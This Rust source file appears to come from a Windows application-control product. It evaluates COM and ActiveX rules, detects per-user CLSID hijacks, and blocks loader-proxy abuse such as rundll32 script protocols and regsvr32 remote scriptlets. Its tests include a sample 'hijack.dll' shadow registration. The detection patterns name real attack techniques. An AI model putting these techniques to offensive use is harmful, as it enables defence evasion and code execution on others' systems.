//! COM object, ActiveX control, `HKLM` vs `HKCU` CLSID shadow detection, and
//! loader-proxy (`rundll32`, `regsvr32`, `control.exe`) controls (#107, ISM-1657).

#![forbid(unsafe_code)]

use std::collections::{BTreeMap, BTreeSet};

use palisade_core::driver_abi::VerdictAction;
use palisade_fileid::package::PackageVersion;
use serde::{Deserialize, Serialize};

use super::dll::glob_match_ci;

/// Native Code Integrity COM host provider scopes (#107).
#[derive(Clone, Copy, Debug, Default, PartialEq, Eq, Hash, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum ComProvider {
    /// Applies across all COM scripting and automation hosts (`AllHostIds`).
    #[default]
    AllHosts,
    /// Legacy browser engine host.
    BrowserEngine,
    /// Office / VBA automation host.
    Vba,
    /// Windows Installer engine.
    Installer,
    /// PowerShell host.
    Powershell,
    /// Windows Script Host (`cscript`/`wscript`).
    ScriptHost,
}

impl ComProvider {
    /// Returns `true` when `self` covers an activation originating from `actual`.
    #[must_use]
    pub const fn covers(self, actual: Self) -> bool {
        matches!(self, Self::AllHosts)
            || matches!(
                (self, actual),
                (Self::BrowserEngine, Self::BrowserEngine)
                    | (Self::Vba, Self::Vba)
                    | (Self::Installer, Self::Installer)
                    | (Self::Powershell, Self::Powershell)
                    | (Self::ScriptHost, Self::ScriptHost)
            )
    }
}

/// COM object activation rule (#107).
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct ComRule {
    /// Stable rule ID.
    pub id: String,
    /// `Allow` or `Deny`.
    pub action: VerdictAction,
    /// Mandatory blocklist deny (base-only in native policy, never overridden).
    pub is_blocklist: bool,
    /// CLSID GUID (e.g. `{F5078F32-C551-11D3-89B9-0000F81FE221}`) or `*`.
    pub clsid: String,
    /// Optional AppID GUID.
    pub appid: Option<String>,
    /// Optional display-name glob.
    pub display_name_glob: Option<String>,
    /// Optional SHA-256 of the registered `InprocServer32` / `LocalServer32` binary.
    pub server_binary_sha256: Option<[u8; 32]>,
    /// Optional verified publisher of the COM server binary.
    pub server_binary_publisher: Option<String>,
    /// Optional host process glob (e.g. `*\wscript.exe`).
    pub host_glob: Option<String>,
    /// Native provider scope.
    pub provider: ComProvider,
}

impl ComRule {
    /// Returns `true` when `req` satisfies every matcher configured on this rule.
    #[must_use]
    pub fn matches(&self, req: &ComActivationRequest) -> bool {
        if !self.provider.covers(req.provider) {
            return false;
        }
        if self.clsid.trim() != "*" && normalize_guid(&self.clsid) != normalize_guid(&req.clsid) {
            return false;
        }
        if let Some(want_appid) = &self.appid {
            match &req.appid {
                Some(got) if normalize_guid(want_appid) == normalize_guid(got) => {}
                _ => return false,
            }
        }
        if let Some(glob) = &self.display_name_glob {
            match &req.display_name {
                Some(name) if glob_match_ci(glob, name) => {}
                _ => return false,
            }
        }
        if let Some(want_hash) = self.server_binary_sha256
            && req.server_binary_sha256 != Some(want_hash)
        {
            return false;
        }
        if let Some(want_pub) = &self.server_binary_publisher {
            match &req.server_binary_publisher {
                Some(got) if got.eq_ignore_ascii_case(want_pub) => {}
                _ => return false,
            }
        }
        if let Some(host_glob) = &self.host_glob
            && !glob_match_ci(host_glob, &req.host_process)
        {
            return false;
        }
        true
    }
}

/// One COM object instantiation request (#107).
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct ComActivationRequest {
    /// Target CLSID GUID.
    pub clsid: String,
    /// Optional AppID GUID.
    pub appid: Option<String>,
    /// Optional registry display name / ProgID.
    pub display_name: Option<String>,
    /// Path of the hosting `InprocServer32` / `LocalServer32` binary, if resolved.
    pub server_binary_path: Option<String>,
    /// SHA-256 of the server binary, if hashed.
    pub server_binary_sha256: Option<[u8; 32]>,
    /// Verified publisher of the server binary, if signed.
    pub server_binary_publisher: Option<String>,
    /// Host executable requesting activation.
    pub host_process: String,
    /// Host provider category.
    pub provider: ComProvider,
}

/// Evaluates `req` against `rules` with blocklist-first, deny-wins precedence (#107).
#[must_use]
pub fn evaluate_com_activation(
    rules: &[ComRule],
    req: &ComActivationRequest,
) -> (VerdictAction, Option<String>) {
    if let Some(r) = rules
        .iter()
        .find(|r| r.is_blocklist && r.action == VerdictAction::Deny && r.matches(req))
    {
        return (VerdictAction::Deny, Some(r.id.clone()));
    }
    if let Some(r) = rules
        .iter()
        .find(|r| r.action == VerdictAction::Deny && r.matches(req))
    {
        return (VerdictAction::Deny, Some(r.id.clone()));
    }
    if let Some(r) = rules
        .iter()
        .find(|r| r.action == VerdictAction::Allow && r.matches(req))
    {
        return (VerdictAction::Allow, Some(r.id.clone()));
    }
    (VerdictAction::Deny, None)
}

/// ActiveX installation control rule (disabled by default per ISM-1654, #107).
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct ActiveXRule {
    /// Stable rule ID.
    pub id: String,
    /// `Allow` or `Deny`.
    pub action: VerdictAction,
    /// Optional codebase URL or domain glob.
    pub codebase_url_glob: Option<String>,
    /// Optional target CLSID.
    pub clsid: Option<String>,
    /// Optional inclusive minimum control version.
    pub version_min: Option<PackageVersion>,
    /// Optional inclusive maximum control version.
    pub version_max: Option<PackageVersion>,
    /// Optional CAB SHA-1 digest.
    pub cab_sha1: Option<[u8; 20]>,
    /// Optional CAB SHA-256 digest (key for approval requests).
    pub cab_sha256: Option<[u8; 32]>,
    /// Require valid Authenticode signature (default `true`).
    pub require_signed: bool,
}

/// One ActiveX control installation request (#107).
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct ActiveXInstallRequest {
    /// Download codebase URL.
    pub codebase_url: String,
    /// Control CLSID.
    pub clsid: String,
    /// Control version.
    pub version: PackageVersion,
    /// Optional CAB SHA-1 digest.
    pub cab_sha1: Option<[u8; 20]>,
    /// Optional CAB SHA-256 digest.
    pub cab_sha256: Option<[u8; 32]>,
    /// Whether the CAB/OCX carries a valid signature.
    pub is_signed: bool,
}

/// Evaluates an ActiveX installation request (#107).
///
/// When `activex_feature_enabled` is `false` (the ISM-1654 default), all ActiveX
/// installs are denied.
#[must_use]
pub fn evaluate_activex_install(
    activex_feature_enabled: bool,
    rules: &[ActiveXRule],
    req: &ActiveXInstallRequest,
) -> (VerdictAction, Option<String>) {
    if !activex_feature_enabled {
        return (VerdictAction::Deny, None);
    }
    let matches_rule = |r: &ActiveXRule| {
        if r.require_signed && !req.is_signed {
            return false;
        }
        if let Some(glob) = &r.codebase_url_glob
            && !glob_match_ci(glob, &req.codebase_url)
        {
            return false;
        }
        if let Some(clsid) = &r.clsid
            && normalize_guid(clsid) != normalize_guid(&req.clsid)
        {
            return false;
        }
        if let Some(min) = r.version_min
            && req.version < min
        {
            return false;
        }
        if let Some(max) = r.version_max
            && req.version > max
        {
            return false;
        }
        if let Some(sha1) = r.cab_sha1
            && req.cab_sha1 != Some(sha1)
        {
            return false;
        }
        if let Some(sha256) = r.cab_sha256
            && req.cab_sha256 != Some(sha256)
        {
            return false;
        }
        true
    };
    if let Some(r) = rules
        .iter()
        .find(|r| r.action == VerdictAction::Deny && matches_rule(r))
    {
        return (VerdictAction::Deny, Some(r.id.clone()));
    }
    if let Some(r) = rules
        .iter()
        .find(|r| r.action == VerdictAction::Allow && matches_rule(r))
    {
        return (VerdictAction::Allow, Some(r.id.clone()));
    }
    (VerdictAction::Deny, None)
}

/// Registry hive holding a COM class registration (#107).
#[derive(Clone, Copy, Debug, PartialEq, Eq, Hash, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum RegistryHive {
    /// Machine-wide `HKLM\SOFTWARE\Classes\CLSID`.
    Hklm,
    /// Per-user `HKCU\Software\Classes\CLSID` (common COM hijack vector).
    Hkcu,
}

/// One COM server registration indexed from `HKLM` or `HKCU` (#107).
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
pub struct ComRegistration {
    /// Normalised CLSID GUID (`{...}` uppercase).
    pub clsid: String,
    /// Optional AppID GUID.
    pub appid: Option<String>,
    /// Registry display name / ProgID.
    pub display_name: Option<String>,
    /// `InprocServer32` DLL/OCX path, if registered.
    pub inproc_server32: Option<String>,
    /// `LocalServer32` executable path, if registered.
    pub local_server32: Option<String>,
    /// Source registry hive.
    pub hive: RegistryHive,
}

/// Audit finding raised when a per-user `HKCU` CLSID shadows a machine `HKLM` CLSID (#107).
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
pub struct ComHijackFinding {
    /// Shadowed CLSID GUID.
    pub clsid: String,
    /// Machine-registered server binary path (`HKLM`).
    pub hklm_server: Option<String>,
    /// User-registered shadowing server binary path (`HKCU`).
    pub hkcu_server: Option<String>,
}

/// Indexed view of `HKLM` and `HKCU` COM registrations supporting DLL→CLSID
/// attribution and per-user COM hijack detection (#107).
#[derive(Clone, Debug, Default)]
pub struct ComIndex {
    hklm: BTreeMap<String, ComRegistration>,
    hkcu: BTreeMap<String, ComRegistration>,
    by_server_path: BTreeMap<String, BTreeSet<String>>,
}

impl ComIndex {
    /// Creates an empty COM registration index.
    #[must_use]
    pub fn new() -> Self {
        Self::default()
    }

    /// Inserts or replaces a registration from `HKLM` or `HKCU`.
    pub fn upsert(&mut self, mut reg: ComRegistration) {
        reg.clsid = normalize_guid(&reg.clsid);
        for path in [
            reg.inproc_server32.as_deref(),
            reg.local_server32.as_deref(),
        ]
        .into_iter()
        .flatten()
        {
            let key = normalize_path_key(path);
            if !key.is_empty() {
                self.by_server_path
                    .entry(key)
                    .or_default()
                    .insert(reg.clsid.clone());
            }
        }
        match reg.hive {
            RegistryHive::Hklm => {
                self.hklm.insert(reg.clsid.clone(), reg);
            }
            RegistryHive::Hkcu => {
                self.hkcu.insert(reg.clsid.clone(), reg);
            }
        }
    }

    /// Returns all CLSIDs registered to the given DLL or EXE server path (#107).
    #[must_use]
    pub fn clsids_for_server_path(&self, path: &str) -> Vec<String> {
        let key = normalize_path_key(path);
        self.by_server_path
            .get(&key)
            .map(|set| set.iter().cloned().collect())
            .unwrap_or_default()
    }

    /// Returns all indexed [`ComRegistration`] records registered to `path`, preserving
    /// per-registration `appid`, `display_name`, and hive metadata (#107).
    #[must_use]
    pub fn registrations_for_server_path(&self, path: &str) -> Vec<&ComRegistration> {
        let key = normalize_path_key(path);
        let Some(clsids) = self.by_server_path.get(&key) else {
            return Vec::new();
        };
        let mut regs = Vec::new();
        for clsid in clsids {
            // Prefer per-user HKCU registration when it matches `path` (matches Windows COM resolution order),
            // and include HKLM registration when it matches `path`.
            if let Some(reg) = self.hkcu.get(clsid)
                && registration_matches_path_key(reg, &key)
            {
                regs.push(reg);
            }
            if let Some(reg) = self.hklm.get(clsid)
                && registration_matches_path_key(reg, &key)
            {
                regs.push(reg);
            }
        }
        regs
    }

    /// Detects every per-user `HKCU` CLSID registration that shadows an `HKLM` machine CLSID (#107).
    #[must_use]
    pub fn detect_hkcu_shadows(&self) -> Vec<ComHijackFinding> {
        let mut findings = Vec::new();
        for (clsid, user_reg) in &self.hkcu {
            if let Some(machine_reg) = self.hklm.get(clsid) {
                findings.push(ComHijackFinding {
                    clsid: clsid.clone(),
                    hklm_server: machine_reg
                        .inproc_server32
                        .clone()
                        .or_else(|| machine_reg.local_server32.clone()),
                    hkcu_server: user_reg
                        .inproc_server32
                        .clone()
                        .or_else(|| user_reg.local_server32.clone()),
                });
            }
        }
        findings
    }
}

/// Parsed loader-proxy invocation for `rundll32.exe`, `regsvr32.exe`, or `control.exe` (#107).
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
#[serde(tag = "proxy", rename_all = "snake_case")]
pub enum ProxyInvocation {
    /// `rundll32.exe <target>[,<export>] [args...]` (including `javascript:` and `Control_RunDLL`).
    Rundll32 {
        /// Target library or script URI.
        target: String,
        /// Optional export name or ordinal.
        export_name: Option<String>,
        /// True when `target` uses a script protocol such as `javascript:` or `vbscript:`.
        is_script_protocol: bool,
        /// Extracted `.cpl` path when invoked via `shell32.dll,Control_RunDLL <applet.cpl>`.
        cpl_target: Option<String>,
    },
    /// `regsvr32.exe [/s] [/n] [/u] [/i[:cmdline]] <dll>`.
    Regsvr32 {
        /// Target DLL (e.g. `scrobj.dll` or custom `.ocx`/`.dll`).
        target_dll: String,
        /// Optional `/i:<arg>` scriptlet path or URL.
        install_arg: Option<String>,
        /// True when invoking the `scrobj.dll` / `.sct` scriptlet proxy form.
        is_scriptlet_form: bool,
        /// True when `/i:` references a remote HTTP/HTTPS/UNC scriptlet.
        is_remote_scriptlet: bool,
        /// Whether `/s` (silent) was passed.
        silent: bool,
        /// Whether `/u` (unregister) was passed.
        unregister: bool,
    },
    /// `control.exe <applet.cpl> [args...]`.
    ControlExe {
        /// Target `.cpl` file path or canonical control panel name.
        cpl_target: String,
        /// Trailing applet arguments.
        args: Vec<String>,
    },
}

/// Policy knobs for evaluating loader-proxy invocations (#107).
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct ProxyPolicy {
    /// Enforce `.cpl` control panel applet targets (default `true`, #107).
    pub enforce_cpl: bool,
    /// Block `rundll32` `javascript:`/`vbscript:` protocol invocations (default `true`).
    pub block_rundll32_script_protocol: bool,
    /// Block `regsvr32` scriptlet (`/i:` + `scrobj.dll`/`.sct`) invocations (default `true`).
    pub block_regsvr32_scriptlets: bool,
    /// Optional allowlist of permitted `rundll32` export names (case-insensitive).
    pub allowed_exports: Vec<String>,
    /// Explicitly denied `rundll32` export names (case-insensitive).
    pub denied_exports: Vec<String>,
}

impl Default for ProxyPolicy {
    fn default() -> Self {
        Self {
            enforce_cpl: true,
            block_rundll32_script_protocol: true,
            block_regsvr32_scriptlets: true,
            allowed_exports: Vec::new(),
            denied_exports: Vec::new(),
        }
    }
}

/// Decision returned by [`evaluate_proxy_invocation`] (#107).
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct ProxyDecision {
    /// Action (`Allow` means proxy-level checks passed and every entry in
    /// `library_targets_to_evaluate` must still pass standard library policy evaluation;
    /// `Deny` blocks immediately).
    pub verdict: VerdictAction,
    /// Underlying file targets (`.dll`, `.ocx`, `.cpl`, or renamed PE) that must ALL be
    /// evaluated as libraries. When `enforce_cpl` is enabled on `rundll32 <dll>,Control_RunDLL <cpl>`,
    /// both the loader DLL and the `.cpl` applet target are included.
    pub library_targets_to_evaluate: Vec<String>,
    /// Audit alert tag (e.g. `regsvr32_remote_scriptlet`, `rundll32_script_protocol`).
    pub alert_tag: Option<&'static str>,
    /// Human-readable reason.
    pub reason: String,
}

/// Parses a Windows command line using `CommandLineToArgvW`-compatible quoting rules (#107).
#[must_use]
pub fn parse_windows_cmdline(cmdline: &str) -> Vec<String> {
    let mut args = Vec::new();
    let chars: Vec<char> = cmdline.chars().collect();
    let mut i = 0usize;

    while i < chars.len() {
        while chars.get(i).is_some_and(|c| *c == ' ' || *c == '\t') {
            i += 1;
        }
        if i >= chars.len() {
            break;
        }
        let mut arg = String::new();
        let mut in_quotes = false;
        while let Some(&ch) = chars.get(i) {
            if !in_quotes && (ch == ' ' || ch == '\t') {
                break;
            }
            if ch == '\\' {
                let mut slashes = 0usize;
                while chars.get(i) == Some(&'\\') {
                    slashes += 1;
                    i += 1;
                }
                if chars.get(i) == Some(&'"') {
                    for _ in 0..(slashes / 2) {
                        arg.push('\\');
                    }
                    if slashes % 2 == 1 {
                        arg.push('"');
                        i += 1;
                    }
                } else {
                    for _ in 0..slashes {
                        arg.push('\\');
                    }
                }
            } else if ch == '"' {
                if in_quotes && chars.get(i + 1) == Some(&'"') {
                    arg.push('"');
                    i += 2;
                } else {
                    in_quotes = !in_quotes;
                    i += 1;
                }
            } else {
                arg.push(ch);
                i += 1;
            }
        }
        args.push(arg);
    }
    args
}

/// Extracts a [`ProxyInvocation`] from an executable name/path and full command line (#107).
#[must_use]
pub fn extract_proxy_invocation(executable: &str, cmdline: &str) -> Option<ProxyInvocation> {
    let exe_name = executable
        .rsplit(['\\', '/'])
        .next()
        .unwrap_or(executable)
        .to_ascii_lowercase();
    let argv = parse_windows_cmdline(cmdline);
    let args = if argv.len() > 1 {
        argv.get(1..).unwrap_or(&[])
    } else {
        &[]
    };

    match exe_name.as_str() {
        "rundll32.exe" | "rundll32" => parse_rundll32(args),
        "regsvr32.exe" | "regsvr32" => parse_regsvr32(args),
        "control.exe" | "control" => parse_control_exe(args),
        _ => None,
    }
}

fn is_control_rundll_export(export: &str) -> bool {
    export.eq_ignore_ascii_case("Control_RunDLL")
        || export.eq_ignore_ascii_case("Control_RunDLLA")
        || export.eq_ignore_ascii_case("Control_RunDLLW")
        || export.eq_ignore_ascii_case("Control_RunDLLAsUser")
        || export.eq_ignore_ascii_case("Control_RunDLLAsUserA")
        || export.eq_ignore_ascii_case("Control_RunDLLAsUserW")
}

fn parse_rundll32(args: &[String]) -> Option<ProxyInvocation> {
    let first = args.first()?.trim();
    if first.is_empty() {
        return None;
    }
    let lower_first = first.to_ascii_lowercase();
    if lower_first.starts_with("javascript:") || lower_first.starts_with("vbscript:") {
        return Some(ProxyInvocation::Rundll32 {
            target: first.to_owned(),
            export_name: None,
            is_script_protocol: true,
            cpl_target: None,
        });
    }

    let next_export = |start_idx: usize| -> (Option<String>, usize) {
        let mut idx = start_idx;
        while let Some(raw) = args.get(idx) {
            let candidate = raw.trim().trim_start_matches(',').trim();
            if !candidate.is_empty() {
                return (Some(candidate.to_owned()), idx + 1);
            }
            idx += 1;
        }
        (None, idx)
    };

    let (target, export_name, trailing_start) = if let Some((file, export)) = first.split_once(',')
    {
        let exp = export.trim().trim_start_matches(',').trim();
        let (exp_opt, next_idx) = if exp.is_empty() {
            next_export(1)
        } else {
            (Some(exp.to_owned()), 1)
        };
        (file.trim().to_owned(), exp_opt, next_idx)
    } else {
        let (exp_opt, next_idx) = next_export(1);
        (first.to_owned(), exp_opt, next_idx)
    };

    let is_script_protocol = target.to_ascii_lowercase().starts_with("javascript:")
        || target.to_ascii_lowercase().starts_with("vbscript:")
        || args.iter().any(|a| {
            let l = a.to_ascii_lowercase();
            l.contains("javascript:") || l.contains("vbscript:")
        });

    let cpl_target = if export_name.as_deref().is_some_and(is_control_rundll_export) {
        args.get(trailing_start)
            .map(|a| a.split(',').next().unwrap_or(a).trim().to_owned())
            .filter(|s| !s.is_empty())
    } else {
        None
    };

    Some(ProxyInvocation::Rundll32 {
        target,
        export_name,
        is_script_protocol,
        cpl_target,
    })
}

fn is_regsvr32_flag(arg: &str) -> bool {
    (arg.starts_with('/') && !arg.starts_with("//")) || arg.starts_with('-')
}

fn is_remote_scriptlet_arg(arg: &str) -> bool {
    let trimmed = arg.trim();
    let lower = trimmed.to_ascii_lowercase();
    if lower.starts_with("http://")
        || lower.starts_with("https://")
        || lower.starts_with("ftp://")
        || trimmed.starts_with(r"\\")
        || trimmed.starts_with("//")
    {
        return true;
    }
    if let Some(after_scheme) = trimmed
        .get(..5)
        .filter(|s| s.eq_ignore_ascii_case("file:"))
        .and_then(|_| trimmed.get(5..))
    {
        if let Some(after_slashes) = after_scheme.strip_prefix("//") {
            if after_slashes.starts_with('\\') {
                return true;
            }
            if let Some(path_part) = after_slashes.strip_prefix('/') {
                return path_part.starts_with(['/', '\\']);
            }
            let host = after_slashes
                .split(['/', '\\', '?', '#'])
                .next()
                .unwrap_or("");
            if host.eq_ignore_ascii_case("localhost") {
                let rest = &after_slashes[host.len()..];
                return rest
                    .strip_prefix('/')
                    .is_some_and(|p| p.starts_with(['/', '\\']));
            }
            return !host.is_empty();
        }
        return after_scheme.starts_with(r"\\");
    }
    false
}

fn parse_regsvr32(args: &[String]) -> Option<ProxyInvocation> {
    let mut silent = false;
    let mut unregister = false;
    let mut install_arg: Option<String> = None;
    let mut target_dll: Option<String> = None;

    let mut i = 0;
    while i < args.len() {
        let trimmed = args[i].trim();
        let lower = trimmed.to_ascii_lowercase();
        if lower == "/s" || lower == "-s" {
            silent = true;
        } else if lower == "/u" || lower == "-u" {
            unregister = true;
        } else if lower == "/n" || lower == "-n" || lower == "/e" || lower == "-e" {
            // Valid regsvr32 flags.
        } else if lower == "/i" || lower == "-i" || lower == "/i:" || lower == "-i:" {
            let next_non_flag = args
                .get(i + 1)
                .map(|s| s.trim())
                .filter(|s| !s.is_empty() && !is_regsvr32_flag(s));
            let remaining_positionals = args[i + 1..]
                .iter()
                .map(|s| s.trim())
                .filter(|s| !s.is_empty() && !is_regsvr32_flag(s))
                .count();
            if let Some(val) = next_non_flag
                && (target_dll.is_some() || remaining_positionals >= 2)
            {
                install_arg = Some(val.to_owned());
                i += 1;
            } else {
                install_arg = Some(String::new());
            }
        } else if lower.starts_with("/i:") || lower.starts_with("-i:") {
            install_arg = Some(trimmed.get(3..).unwrap_or("").trim().to_owned());
        } else if !trimmed.is_empty() && !is_regsvr32_flag(trimmed) && target_dll.is_none() {
            target_dll = Some(trimmed.to_owned());
        }
        i += 1;
    }

    let target_dll = target_dll?;
    let target_base = target_dll
        .rsplit(['\\', '/'])
        .next()
        .unwrap_or(&target_dll)
        .trim_end_matches('.')
        .to_ascii_lowercase();
    let is_scrobj = target_base == "scrobj.dll" || target_base == "scrobj";
    let is_remote_scriptlet = install_arg.as_deref().is_some_and(is_remote_scriptlet_arg);
    let is_sct_file = install_arg
        .as_deref()
        .is_some_and(|i| i.to_ascii_lowercase().ends_with(".sct"));
    let is_scriptlet_form = is_scrobj || is_remote_scriptlet || is_sct_file;

    Some(ProxyInvocation::Regsvr32 {
        target_dll,
        install_arg,
        is_scriptlet_form,
        is_remote_scriptlet,
        silent,
        unregister,
    })
}

fn parse_control_exe(args: &[String]) -> Option<ProxyInvocation> {
    let first = args.first()?.trim();
    if first.is_empty() {
        return None;
    }
    let cpl_target = first.split(',').next().unwrap_or(first).trim().to_owned();
    let rest = args.get(1..).unwrap_or(&[]).to_vec();
    Some(ProxyInvocation::ControlExe {
        cpl_target,
        args: rest,
    })
}

/// Evaluates a parsed [`ProxyInvocation`] against [`ProxyPolicy`] (#107).
// threat: T-native-07
#[must_use]
pub fn evaluate_proxy_invocation(
    invocation: &ProxyInvocation,
    policy: &ProxyPolicy,
) -> ProxyDecision {
    match invocation {
        ProxyInvocation::Rundll32 {
            target,
            export_name,
            is_script_protocol,
            cpl_target,
        } => {
            if *is_script_protocol && policy.block_rundll32_script_protocol {
                return ProxyDecision {
                    verdict: VerdictAction::Deny,
                    library_targets_to_evaluate: vec![target.clone()],
                    alert_tag: Some("rundll32_script_protocol"),
                    reason: "rundll32 script protocol invocation is blocked (#107)".into(),
                };
            }
            if let Some(exp) = export_name {
                if policy
                    .denied_exports
                    .iter()
                    .any(|d| d.eq_ignore_ascii_case(exp))
                {
                    return ProxyDecision {
                        verdict: VerdictAction::Deny,
                        library_targets_to_evaluate: vec![target.clone()],
                        alert_tag: Some("rundll32_denied_export"),
                        reason: format!("rundll32 export `{exp}` is denied by policy"),
                    };
                }
                if !policy.allowed_exports.is_empty()
                    && !policy
                        .allowed_exports
                        .iter()
                        .any(|a| a.eq_ignore_ascii_case(exp))
                {
                    return ProxyDecision {
                        verdict: VerdictAction::Deny,
                        library_targets_to_evaluate: vec![target.clone()],
                        alert_tag: Some("rundll32_export_not_allowed"),
                        reason: format!("rundll32 export `{exp}` is not in allowed_exports"),
                    };
                }
            }
            let mut eval_targets = vec![target.clone()];
            if policy.enforce_cpl
                && let Some(cpl) = cpl_target
                && !cpl.eq_ignore_ascii_case(target)
            {
                eval_targets.push(cpl.clone());
            }
            ProxyDecision {
                verdict: VerdictAction::Allow,
                library_targets_to_evaluate: eval_targets,
                alert_tag: None,
                reason: "evaluate target file(s) as libraries".into(),
            }
        }
        ProxyInvocation::Regsvr32 {
            target_dll,
            is_scriptlet_form,
            is_remote_scriptlet,
            ..
        } => {
            if *is_scriptlet_form && policy.block_regsvr32_scriptlets {
                return ProxyDecision {
                    verdict: VerdictAction::Deny,
                    library_targets_to_evaluate: vec![target_dll.clone()],
                    alert_tag: Some(if *is_remote_scriptlet {
                        "regsvr32_remote_scriptlet"
                    } else {
                        "regsvr32_scriptlet"
                    }),
                    reason: "regsvr32 scriptlet invocation is blocked (#107)".into(),
                };
            }
            ProxyDecision {
                verdict: VerdictAction::Allow,
                library_targets_to_evaluate: vec![target_dll.clone()],
                alert_tag: is_remote_scriptlet.then_some("regsvr32_remote_scriptlet"),
                reason: "evaluate target DLL/OCX as a library".into(),
            }
        }
        ProxyInvocation::ControlExe { cpl_target, .. } => ProxyDecision {
            verdict: VerdictAction::Allow,
            library_targets_to_evaluate: if policy.enforce_cpl {
                vec![cpl_target.clone()]
            } else {
                Vec::new()
            },
            alert_tag: None,
            reason: "evaluate control panel applet as a library".into(),
        },
    }
}

fn normalize_guid(guid: &str) -> String {
    let trimmed = guid.trim().trim_matches(|c| c == '{' || c == '}');
    format!("{{{}}}", trimmed.to_ascii_uppercase())
}

fn normalize_path_key(path: &str) -> String {
    path.trim().replace('/', "\\").to_ascii_lowercase()
}

fn registration_matches_path_key(reg: &ComRegistration, key: &str) -> bool {
    reg.inproc_server32
        .as_deref()
        .is_some_and(|p| normalize_path_key(p) == key)
        || reg
            .local_server32
            .as_deref()
            .is_some_and(|p| normalize_path_key(p) == key)
}

/// Infers the native [`ComProvider`] category from a host executable image path (#107).
#[must_use]
pub fn infer_com_provider(host_image_path: &str) -> ComProvider {
    let base = host_image_path
        .rsplit(['\\', '/'])
        .next()
        .unwrap_or(host_image_path)
        .to_ascii_lowercase();
    match base.as_str() {
        "powershell.exe" | "pwsh.exe" => ComProvider::Powershell,
        "wscript.exe" | "cscript.exe" => ComProvider::ScriptHost,
        "msiexec.exe" => ComProvider::Installer,
        "winword.exe" | "excel.exe" | "powerpnt.exe" | "outlook.exe" | "msaccess.exe" => {
            ComProvider::Vba
        }
        "iexplore.exe" | "mshta.exe" => ComProvider::BrowserEngine,
        _ => ComProvider::AllHosts,
    }
}

#[cfg(test)]
mod tests {
    #![allow(clippy::unwrap_used)]

    use super::*;

    #[test]
    fn com_rule_and_activex_evaluation() {
        let rules = vec![
            ComRule {
                id: "allow-xml".into(),
                action: VerdictAction::Allow,
                is_blocklist: false,
                clsid: "{f5078f32-c551-11d3-89b9-0000f81fe221}".into(),
                appid: None,
                display_name_glob: Some("*XML*".into()),
                server_binary_sha256: None,
                server_binary_publisher: Some("OS Vendor".into()),
                host_glob: Some(r"*\wscript.exe".into()),
                provider: ComProvider::ScriptHost,
            },
            ComRule {
                id: "deny-shell".into(),
                action: VerdictAction::Deny,
                is_blocklist: true,
                clsid: "{72C24DD5-D70A-438B-8A42-98424B88AFB8}".into(),
                appid: None,
                display_name_glob: None,
                server_binary_sha256: None,
                server_binary_publisher: None,
                host_glob: None,
                provider: ComProvider::AllHosts,
            },
        ];

        let allowed = ComActivationRequest {
            clsid: "F5078F32-C551-11D3-89B9-0000F81FE221".into(),
            appid: None,
            display_name: Some("DOMDocument XML Parser".into()),
            server_binary_path: Some(r"C:\Windows\System32\msxml3.dll".into()),
            server_binary_sha256: None,
            server_binary_publisher: Some("OS Vendor".into()),
            host_process: r"C:\Windows\System32\wscript.exe".into(),
            provider: ComProvider::ScriptHost,
        };
        assert_eq!(
            evaluate_com_activation(&rules, &allowed),
            (VerdictAction::Allow, Some("allow-xml".into()))
        );

        let blocked = ComActivationRequest {
            clsid: "{72C24DD5-D70A-438B-8A42-98424B88AFB8}".into(),
            appid: None,
            display_name: Some("WScript.Shell".into()),
            server_binary_path: None,
            server_binary_sha256: None,
            server_binary_publisher: None,
            host_process: r"C:\Windows\System32\wscript.exe".into(),
            provider: ComProvider::ScriptHost,
        };
        assert_eq!(
            evaluate_com_activation(&rules, &blocked),
            (VerdictAction::Deny, Some("deny-shell".into()))
        );

        // ActiveX is off by default (ISM-1654).
        let ax_req = ActiveXInstallRequest {
            codebase_url: "https://intranet.example/ctrl.cab".into(),
            clsid: "{11111111-2222-3333-4444-555555555555}".into(),
            version: PackageVersion(1, 2, 0, 0),
            cab_sha1: None,
            cab_sha256: Some([0xab; 32]),
            is_signed: true,
        };
        let ax_rules = vec![ActiveXRule {
            id: "allow-lob-ax".into(),
            action: VerdictAction::Allow,
            codebase_url_glob: Some("https://intranet.example/*".into()),
            clsid: Some("{11111111-2222-3333-4444-555555555555}".into()),
            version_min: Some(PackageVersion(1, 0, 0, 0)),
            version_max: Some(PackageVersion(2, 0, 0, 0)),
            cab_sha1: None,
            cab_sha256: Some([0xab; 32]),
            require_signed: true,
        }];
        assert_eq!(
            evaluate_activex_install(false, &ax_rules, &ax_req).0,
            VerdictAction::Deny
        );
        assert_eq!(
            evaluate_activex_install(true, &ax_rules, &ax_req),
            (VerdictAction::Allow, Some("allow-lob-ax".into()))
        );
    }

    #[test]
    fn com_index_attributes_dll_paths_and_detects_hkcu_clsid_shadows() {
        let mut idx = ComIndex::new();
        idx.upsert(ComRegistration {
            clsid: "{b5f8350b-0548-48b1-a6ee-88bd00b4a5e7}".into(),
            appid: None,
            display_name: Some("AccServerDocMgr".into()),
            inproc_server32: Some(r"C:\Windows\System32\oleacc.dll".into()),
            local_server32: None,
            hive: RegistryHive::Hklm,
        });
        idx.upsert(ComRegistration {
            clsid: "{B5F8350B-0548-48B1-A6EE-88BD00B4A5E7}".into(),
            appid: None,
            display_name: Some("Shadowed".into()),
            inproc_server32: Some(r"C:\Users\alice\AppData\Local\hijack.dll".into()),
            local_server32: None,
            hive: RegistryHive::Hkcu,
        });

        assert_eq!(
            idx.clsids_for_server_path(r"C:\Users\alice\AppData\Local\hijack.dll"),
            vec!["{B5F8350B-0548-48B1-A6EE-88BD00B4A5E7}"]
        );
        let shadows = idx.detect_hkcu_shadows();
        assert_eq!(shadows.len(), 1);
        assert_eq!(
            shadows[0].hkcu_server.as_deref(),
            Some(r"C:\Users\alice\AppData\Local\hijack.dll")
        );
    }

    #[test]
    fn loader_proxy_extractors_handle_rundll32_regsvr32_and_control_exe() {
        let policy = ProxyPolicy::default();

